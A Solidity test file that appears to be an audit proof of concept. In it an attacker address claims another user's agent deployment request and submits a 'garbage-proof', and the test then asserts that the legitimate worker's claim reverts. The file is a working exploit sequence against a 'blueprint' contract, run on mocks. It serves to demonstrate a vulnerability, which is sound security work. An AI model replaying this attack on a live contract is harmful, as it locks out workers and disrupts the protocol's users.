// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_213_L13b1_r2 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xCAFE);
    address internal constant LEGIT_WORKER = address(0x1234);

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        _setupPayments();
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 rid1 = _createAgentRequest(pid1, "proposal1");
        bytes32 rid2 = _createAgentRequest(pid2, "proposal2");

        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, rid1)
        );
        assertTrue(okBefore, "before probe failed");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, rid2);
        vm.prank(ATTACKER);
        blueprint.submitProofOfDeployment(pid2, rid2, "garbage-proof");

        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, rid2)
        );
        assertFalse(okAfter, "after probe should revert");
    }

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createAgentRequest(bytes32 pid, string memory proposal) private returns (bytes32 rid) {
        vm.prank(VICTIM);
        rid = blueprint.createAgentWithToken(pid, proposal, address(0), "server", address(mockToken));
    }
}
